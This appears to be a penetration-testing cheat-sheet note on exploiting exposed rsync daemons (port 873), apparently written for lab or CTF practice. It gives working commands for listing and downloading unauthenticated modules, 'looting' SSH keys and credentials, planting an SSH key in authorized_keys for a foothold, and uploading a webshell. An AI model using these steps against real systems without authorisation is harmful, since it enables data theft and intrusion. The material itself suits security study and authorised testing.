---
tags: [service]
---
# 873 - rsync

> Remote file-sync daemon. Frequently exposes **unauthenticated modules** you can list, download in full, and
> often write to — a direct source-leak and sometimes a foothold.
> Related: [[Service Enumeration Methodology]] · [[111 - RPCbind and NFS]] · [[22 - SSH]] · [[File Transfers]]

## What it is
rsync in **daemon mode** serves named "modules" (like SMB/NFS shares) over TCP 873. Many boxes ship modules
with no auth, world-readable, and sometimes world-writable — so it behaves like anonymous FTP/NFS, and the same
"read every file, can I write?" instincts apply.

## First moves — list the modules
```bash
nmap -p873 -sV --script "rsync-list-modules" $IP
rsync --list-only rsync://$IP/           # enumerate exposed modules (no trailing module = list them all)
```
Each line is a module name (e.g. `files`, `backups`, `home`) you can potentially browse.

## Read everything
```bash
rsync --list-only rsync://$IP/files/           # list contents of a module
rsync -av rsync://$IP/files/ ./loot/           # recursively pull the WHOLE module down
rsync -av rsync://$IP/files/etc/passwd ./      # grab a single known file
```
Loot the usual suspects: SSH keys (`.ssh/id_rsa`), configs, backups (`.bak`/`.zip`), source, credentials.
An `authorized_keys` or `id_rsa` here is an immediate → [[22 - SSH]].

## Write angle → foothold
Test whether the module is writable (the equivalent of FTP `put`):
```bash
echo test > test.txt
rsync -av test.txt rsync://$IP/files/          # succeeds → writable module
```
If the module maps to a user's home, drop an SSH key:
```bash
mkdir .ssh ; cat id_rsa.pub > .ssh/authorized_keys
rsync -av .ssh rsync://$IP/home/user/          # then: ssh -i id_rsa user@$IP → [[22 - SSH]]
```
Writable module over a web root → upload a webshell → [[File Upload Attacks]].

## Authenticated modules
Some modules require a user/password (defined in `rsyncd.secrets`). If you have creds from elsewhere, reuse them:
```bash
rsync -av rsync://user@$IP/protected/ ./ --password-file=pass.txt
# or interactively:
rsync -av rsync://user@$IP/protected/ ./       # prompts for password
```
→ [[Password Attacks MOC]]

## Pitfalls
- Confusing rsync-**over-SSH** (uses port 22, needs SSH creds) with the standalone **daemon** on 873 — this note
  is the daemon. `rsync://` URI = daemon; `user@host:path` = SSH transport.
- Forgetting the trailing `/` on module paths — rsync is picky and it changes what gets copied.
- Listing a module but not actually pulling and *reading* every file (creds/keys hide in there).
- Not testing writability — a writable module is often the whole foothold.
